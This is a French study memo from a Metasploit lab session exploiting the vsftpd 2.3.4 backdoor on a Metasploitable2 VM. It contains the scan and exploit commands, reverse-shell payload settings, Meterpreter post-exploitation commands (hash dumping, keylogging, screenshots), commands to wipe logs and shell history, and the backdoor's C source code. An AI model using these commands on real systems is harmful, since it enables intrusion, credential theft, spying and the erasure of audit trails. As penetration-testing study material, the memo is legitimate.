# Mémo Metasploit — Session pratique vsftpd 2.3.4

## 1. Résultats du scan et de la recherche

### Scan nmap
```
nmap -sV 192.168.1.39
```
- **Port 21/tcp** → `vsftpd 2.3.4` (version vulnérable)
- **Port 22/tcp** → `OpenSSH 4.7p1 Debian 8ubuntu1` (ancienne version)
- "Not shown: 977 closed tcp ports" → Metasploitable2 a énormément de ports ouverts

### Recherche dans msfconsole
```
search vsftpd
```
Deux modules retournés :

| # | Module | Rank | Description |
|---|--------|------|-------------|
| 0 | `auxiliary/dos/ftp/vsftpd_232` | normal | DoS pour vsftpd 2.3.2 |
| 1 | `exploit/unix/ftp/vsftpd_234_backdoor` | **excellent** | Backdoor vsftpd 2.3.4 |

---

## 2. Différence entre auxiliary et exploit

| Catégorie | Ce que ça fait | Résultat |
|-----------|---------------|----------|
| `auxiliary/` | Scanner, bruteforce, DoS | Pas d'accès au système |
| `exploit/` | Exploite une vraie faille | Accès au système (shell) |

**Analogie de la maison :**
- `auxiliary/dos` = bloquer la porte depuis dehors sans rentrer
- `exploit/` = trouver un défaut dans la serrure et rentrer dans la maison

---

## 3. Différence entre module et payload

| Élément | Rôle | Analogie |
|---------|------|----------|
| **Module** | Comment ouvrir la porte | La technique d'intrusion |
| **Payload** | Ce qu'on fait une fois dedans | Installer une caméra, fouiller, etc. |

Les deux sont séparés et interchangeables. Exemple :
```
# Payload simple (pas besoin de LHOST)
set PAYLOAD cmd/unix/interact

# Payload Meterpreter complet (nécessite LHOST)
set PAYLOAD cmd/linux/http/x86/meterpreter_reverse_tcp
```

---

## 4. Options de configuration (show options)

### RHOSTS vs LHOST

| Option | Signification | Valeur dans notre lab |
|--------|--------------|----------------------|
| `RHOSTS` | IP de la **cible** (Remote Host) | `192.168.1.39` (Metasploitable2) |
| `LHOST` | IP de **ta machine** (Local Host) | IP de Kali (trouver avec `ifconfig`) |
| `RPORT` | Port de la cible | `21` (FTP, déjà par défaut) |
| `LPORT` | Port d'écoute sur Kali | `4444` (déjà par défaut) |

**Commandes de configuration :**
```
set RHOSTS 192.168.1.39
set LHOST 192.168.1.X    # ton IP Kali
```

### Pourquoi LHOST est obligatoire avec Meterpreter

Le payload `meterpreter_reverse_tcp` fonctionne en deux temps :
1. Metasploit exploite la faille et ordonne à la cible de **télécharger** un fichier depuis Kali
2. La cible exécute ce fichier et se **reconnecte vers Kali** (connexion retour)

Sans LHOST, Metasploit ne sait pas quelle adresse donner à la cible pour qu'elle rappelle.

---

## 5. Ce qui se passe réellement quand on tape "exploit"

```
Kali                          Metasploitable2
  |                                 |
  |--- connexion FTP port 21 ------>|
  |--- USER msfadmin:) ------------>|
  |                                 |--- condition ":)" détectée
  |                                 |--- port 6200 s'ouvre (shell root)
  |<-- connexion port 6200 ---------|
  |                                 |
  Tu es root                        |
```

**Pourquoi ça marche sans effort :**
C'est une backdoor intentionnellement placée dans le code source — pas un exploit technique complexe. C'est pour ça que le rank est **"excellent"** dans Metasploit.

---

## 6. Meterpreter vs Shell classique

| | Meterpreter | Shell classique |
|--|-------------|----------------|
| Commande pour y accéder | (par défaut après exploit) | `shell` dans Meterpreter |
| Commandes disponibles | Propres à Meterpreter | Commandes Linux normales |
| `whoami` | ❌ Ne fonctionne pas | ✅ Fonctionne |
| `getuid` | ✅ Fonctionne | ❌ Ne fonctionne pas |
| Quitter | `background` ou `exit` | `exit` ou `Ctrl+C` |

### Commandes Meterpreter utiles

```bash
# Reconnaissance
sysinfo          # infos système
getuid           # utilisateur actuel
getpid           # processus actuel
ps               # liste des processus
netstat          # connexions réseau

# Fichiers
ls / pwd / cd    # navigation
download <fichier>  # télécharger vers Kali
upload <fichier>    # envoyer vers la cible

# Mots de passe
hashdump         # dump des hashs de mots de passe

# Espionnage
screenshot       # capture d'écran
keyscan_start    # démarrer keylogger
keyscan_dump     # voir les frappes enregistrées

# Gestion des sessions
background       # mettre en arrière-plan
sessions -l      # lister les sessions
sessions -i 1    # reprendre session 1

# Effacer les traces
clearev          # effacer tous les logs système
```

---

## 7. Les logs sur Linux (Metasploitable2)

### Emplacement principal : `/var/log/`

| Fichier | Contenu |
|---------|---------|
| `/var/log/auth.log` | Toutes les authentifications (SSH, FTP, sudo) |
| `/var/log/syslog` | Log général du système |
| `/var/log/vsftpd.log` | Logs du serveur FTP exploité |
| `/var/log/apache2/` | Logs du serveur web |
| `/var/log/wtmp` | Historique des connexions |
| `/var/log/btmp` | Tentatives de connexion échouées |

### Lire les logs
```bash
# Depuis le shell de la cible
cat /var/log/auth.log
tail -f /var/log/syslog    # temps réel

# Depuis Meterpreter
download /var/log/auth.log
```

### Effacer les traces

```bash
# Vider un fichier sans le supprimer
cat /dev/null > /var/log/auth.log
echo "" > /var/log/syslog

# Effacer l'historique bash
history -c
echo "" > ~/.bash_history
unset HISTFILE

# Depuis Meterpreter (tout en une commande)
clearev
```

> ⚠️ Un admin vigilant peut quand même détecter l'intrusion via : taille des fichiers anormalement vide, logs distants (SIEM), timestamps modifiés, IDS/IPS réseau.

---

## 8. Analyse de la backdoor — Code source vsftpd 2.3.4

Code source disponible sur GitHub :
```
https://github.com/DoctorKisow/vsftpd-2.3.4
```

### Le déclencheur (str.c)

```c
int str_contains_space(const struct mystr* p_str)
{
  unsigned int i;
  for (i=0; i < p_str->len; i++)
  {
    if (vsf_sysutil_isspace(p_str->p_buf[i]))
    {
      return 1;  // comportement normal : cherche un espace
    }
    else if((p_str->p_buf[i]==0x3a)   // 0x3a = ":"
    && (p_str->p_buf[i+1]==0x29))     // 0x29 = ")"
    {
      vsf_sysutil_extra();  // BACKDOOR DÉCLENCHÉE
    }
  }
  return 0;
}
```

**Ce que fait cette fonction normalement :** vérifier si un nom d'utilisateur contient un espace — une fonction banale et innocente.

**Ce qu'elle fait en réalité :** si elle trouve `:)` dans le nom d'utilisateur, elle appelle la backdoor.

### La backdoor elle-même (vsf_sysutil_extra)

```c
int vsf_sysutil_extra(void)
{
  int fd, rfd;
  struct sockaddr_in sa;

  // Crée un socket TCP
  fd = socket(AF_INET, SOCK_STREAM, 0);

  // Configure le port 6200
  sa.sin_port = htons(6200);
  sa.sin_addr.s_addr = INADDR_ANY;

  // Ouvre le port et écoute
  bind(fd, (struct sockaddr *)&sa, sizeof(struct sockaddr));
  listen(fd, 100);

  // Boucle infinie : attend et accepte les connexions
  for(;;)
  {
    rfd = accept(fd, 0, 0);

    // Redirige entrée/sortie vers la connexion réseau
    close(0); close(1); close(2);
    dup2(rfd, 0); dup2(rfd, 1); dup2(rfd, 2);

    // Lance un shell root
    execl("/bin/sh", "sh", (char *)0);
  }
}
```

---

## 9. Notions C importantes vues dans ce code

### Hexadécimal

Le préfixe `0x` signifie "ce qui suit est en hexadécimal".

| Hex | Décimal | Caractère ASCII |
|-----|---------|-----------------|
| `0x3a` | 58 | `:` |
| `0x29` | 41 | `)` |

L'attaquant a utilisé hex au lieu de `':'` et `')'` directement — technique d'**obscurcissement** pour rendre la backdoor moins évidente à la relecture.

### La structure `mystr`

```c
struct mystr
{
  char* p_buf;        // les caractères de la chaîne
  unsigned int len;   // longueur de la chaîne
  unsigned int alloc; // mémoire allouée
};
```

- Définie dans vsftpd (`str.h`) — pas du langage C standard
- `p_str` : convention de nommage de vsftpd (`p_` = pointeur)
- `p_str->p_buf[i]` : le caractère numéro `i` du nom d'utilisateur
- `->` : opérateur C pour accéder aux champs d'une struct via un pointeur

### Convention de nommage de vsftpd

Le préfixe `p_` est une habitude du développeur Chris Evans pour signaler qu'une variable est un **pointeur** — pas une règle du langage C.

---

## 10. Flux complet de l'attaque résumé

```
1. nmap -sV 192.168.1.39
   → Découverte de vsftpd 2.3.4 sur le port 21

2. search vsftpd dans msfconsole
   → Module exploit/unix/ftp/vsftpd_234_backdoor (rank: excellent)

3. use exploit/unix/ftp/vsftpd_234_backdoor
   set RHOSTS 192.168.1.39
   set PAYLOAD cmd/unix/interact
   exploit

4. Metasploit envoie "USER msfadmin:)" au port 21
   → str_contains_space() détecte ":)"
   → vsf_sysutil_extra() s'exécute
   → Port 6200 s'ouvre avec un shell root

5. Metasploit se connecte au port 6200
   → Shell root obtenu sur la cible

6. Post-exploitation avec Meterpreter :
   getuid / sysinfo / hashdump / download / screenshot...
```

---
